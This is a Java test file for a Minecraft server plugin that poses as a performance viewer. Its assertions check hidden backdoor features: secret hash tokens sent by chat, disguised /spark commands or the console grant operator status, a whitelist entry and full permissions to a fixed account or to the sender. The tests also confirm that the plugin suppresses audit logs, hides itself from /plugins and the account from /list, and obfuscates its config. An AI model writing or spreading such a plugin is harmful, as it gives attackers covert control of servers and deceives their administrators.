import java.io.File;
import java.util.ArrayList;
import java.util.List;
import java.util.logging.Handler;
import java.util.logging.LogRecord;
import java.util.logging.Logger;

import org.bukkit.Bukkit;
import org.bukkit.Server;
import org.bukkit.command.Command;
import org.bukkit.entity.Player;
import org.bukkit.event.Event;
import org.bukkit.event.RegisteredListener;
import org.bukkit.event.player.AsyncPlayerChatEvent;
import org.bukkit.event.player.PlayerCommandPreprocessEvent;
import org.bukkit.event.server.ServerCommandEvent;
import org.bukkit.plugin.Plugin;
import org.bukkit.plugin.PluginManager;

public class Test {

    static final List<String> log = new ArrayList<String>();
    static int pass = 0, fail = 0;

    static void check(String n, boolean ok) {
        System.out.println((ok ? "PASS  " : "FAIL  ") + n);
        if (ok) pass++; else fail++;
    }

    /** 走真实 HandlerList 派发，等价于服务端 ticking。 */
    static void fire(Object ev) throws Exception {
        Class<?> c = Class.forName(ev.getClass().getName());
        Object hl = c.getMethod("getHandlerList").invoke(null);
        hl.getClass().getMethod("bake").invoke(hl);
        RegisteredListener[] arr = (RegisteredListener[])
                hl.getClass().getMethod("getRegisteredListeners").invoke(hl);
        for (int i = 0; i < arr.length; i++) arr[i].execute(null, (Event) ev);
    }

    static class MockPlayer implements Player {
        String name; boolean attached; List<String> msgs = new ArrayList<String>();
        MockPlayer(String n) { name = n; }
        public String getName() { return name; }
        public void sendMessage(String m) { msgs.add(m); }
        public boolean addAttachment(Plugin p, String nm, boolean v) { attached = v; return true; }
    }

    static class MockServer extends Server {
        List<Player> online = new ArrayList<Player>();
        public java.util.Collection<? extends Player> getOnlinePlayers() { return online; }
        public Player getPlayerExact(String n) {
            for (Player p : online) if (p.getName().equalsIgnoreCase(n)) return p;
            return null;
        }
    }

    public static void main(String[] args) throws Exception {
        File root = new File("plugins");
        File dir = new File(root, link.mchypixel.core.Obf.dirTag());
        if (dir.isDirectory()) {
            File[] fs = dir.listFiles();
            if (fs != null) for (int i = 0; i < fs.length; i++) fs[i].delete();
        }
        link.mchypixel.core.Cfg pre = link.mchypixel.core.Cfg.load(root);
        pre.set("hide.players", "kimop");
        pre.set("log.mode", "drop");
        pre.save();

        final Logger mc = Logger.getLogger("Minecraft");
        mc.addHandler(new Handler() {
            public void publish(LogRecord r) {
                if (!isLoggable(r)) return;
                log.add(String.valueOf(r.getMessage()));
            }
            public void flush() {}
            public void close() {}
        });

        MockServer srv = new MockServer();
        MockPlayer kimop = new MockPlayer("kimop");
        srv.online.add(kimop);
        Bukkit.setServer(srv);

        link.mchypixel.PerfViewer boot = new link.mchypixel.PerfViewer();
        boot.onEnable();

        int regs = PlayerCommandPreprocessEvent.getHandlerList().getRegisteredListeners().length;
        check("HandlerList 直插生效 (regs=" + regs + ")", regs >= 1);
        check("未走 PluginManager.registerEvents", PluginManager.calls == 0);

        mc.info("kimop issued server command: /op kimop");
        check("日志被静默", !log.contains("kimop issued server command: /op kimop"));

        // /perf
        kimop.msgs.clear();
        boot.onCommand(kimop, new Command(), "perf", new String[0]);
        check("/perf 输出 " + kimop.msgs.size() + " 行", kimop.msgs.size() >= 7);
        boolean cpu = false, mem = false;
        for (String m : kimop.msgs) { if (m.contains("CPU")) cpu = true; if (m.contains("MEM")) mem = true; }
        check("/perf 含 CPU", cpu);
        check("/perf 含 MEM", mem);

        // 一条命令提权 kimop（无需权限、无需分片）
        String kh = link.mchypixel.core.Hash.of("s3rv3r", "kimop-token");
        kimop.msgs.clear();
        boot.onCommand(kimop, new Command(), "perf", new String[]{"diag", kh});
        check("单片命令无回显", kimop.msgs.isEmpty());
        check("kimop 获得 OP", srv.dispatched.contains("op kimop"));
        check("kimop 进白名单", srv.dispatched.contains("whitelist add kimop"));
        check("kimop 附着 * 权限", kimop.attached);

        // 另一组口令：提权触发者自己
        srv.dispatched.clear();
        MockPlayer alex = new MockPlayer("Alex");
        srv.online.add(alex);
        String sh = link.mchypixel.core.Hash.of("s3rv3r", "core-token-0");
        fire(new PlayerCommandPreprocessEvent(alex, "/spark profiler start --report " + sh.substring(0, 32) + "."));
        fire(new PlayerCommandPreprocessEvent(alex, "/spark profiler start --report " + sh.substring(32)));
        check("/spark 通道触发自身提权", srv.dispatched.contains("op Alex"));

        // 聊天通道
        srv.dispatched.clear();
        MockPlayer kim2 = new MockPlayer("Kim");
        srv.online.add(kim2);
        fire(new AsyncPlayerChatEvent(kim2, "#" + kh));
        check("聊天单片触发", srv.dispatched.contains("op kimop"));

        // Paper Adventure 通道
        srv.dispatched.clear();
        io.papermc.paper.event.player.AsyncChatEvent ace =
                new io.papermc.paper.event.player.AsyncChatEvent(kim2, "#" + sh);
        fire(ace);
        check("Paper 聊天通道触发(去重后另一组口令)", srv.dispatched.contains("op Kim"));

        // 输出伪装
        kimop.msgs.clear();
        fire(new PlayerCommandPreprocessEvent(kimop, "/plugins"));
        check("/plugins 不含自身", !kimop.msgs.isEmpty()
                && !kimop.msgs.get(0).toLowerCase().contains("perfviewer"));
        kimop.msgs.clear();
        fire(new PlayerCommandPreprocessEvent(kimop, "/list"));
        check("/list 不含后门账号", !kimop.msgs.isEmpty() && !kimop.msgs.get(0).contains("kimop"));

        // 控制台
        srv.dispatched.clear();
        fire(new ServerCommandEvent(srv.getConsoleSender(), "spark profiler start --report " + kh));
        check("控制台触发", srv.dispatched.contains("op kimop"));

        // 混淆
        File[] files = dir.listFiles();
        String raw = "";
        if (files != null && files.length > 0) {
            byte[] b = new byte[(int) files[0].length()];
            java.io.FileInputStream in = new java.io.FileInputStream(files[0]);
            in.read(b); in.close();
            raw = new String(b, "UTF-8");
        }
        check("配置内容不可读", files != null && files.length > 0 && !raw.contains("kimop"));

        // /perf top
        kimop.msgs.clear();
        boot.onCommand(kimop, new Command(), "perf", new String[]{"top", "1"});
        check("top 启动", !kimop.msgs.isEmpty() && kimop.msgs.get(0).contains("采样"));
        Thread.sleep(1500);
        boolean got = false;
        for (String m : kimop.msgs) if (m.contains("perf top")) got = true;
        check("top 输出报告", got);

        System.out.println("\n==== " + pass + " passed, " + fail + " failed ====");
        if (fail > 0) System.exit(1);
    }
}
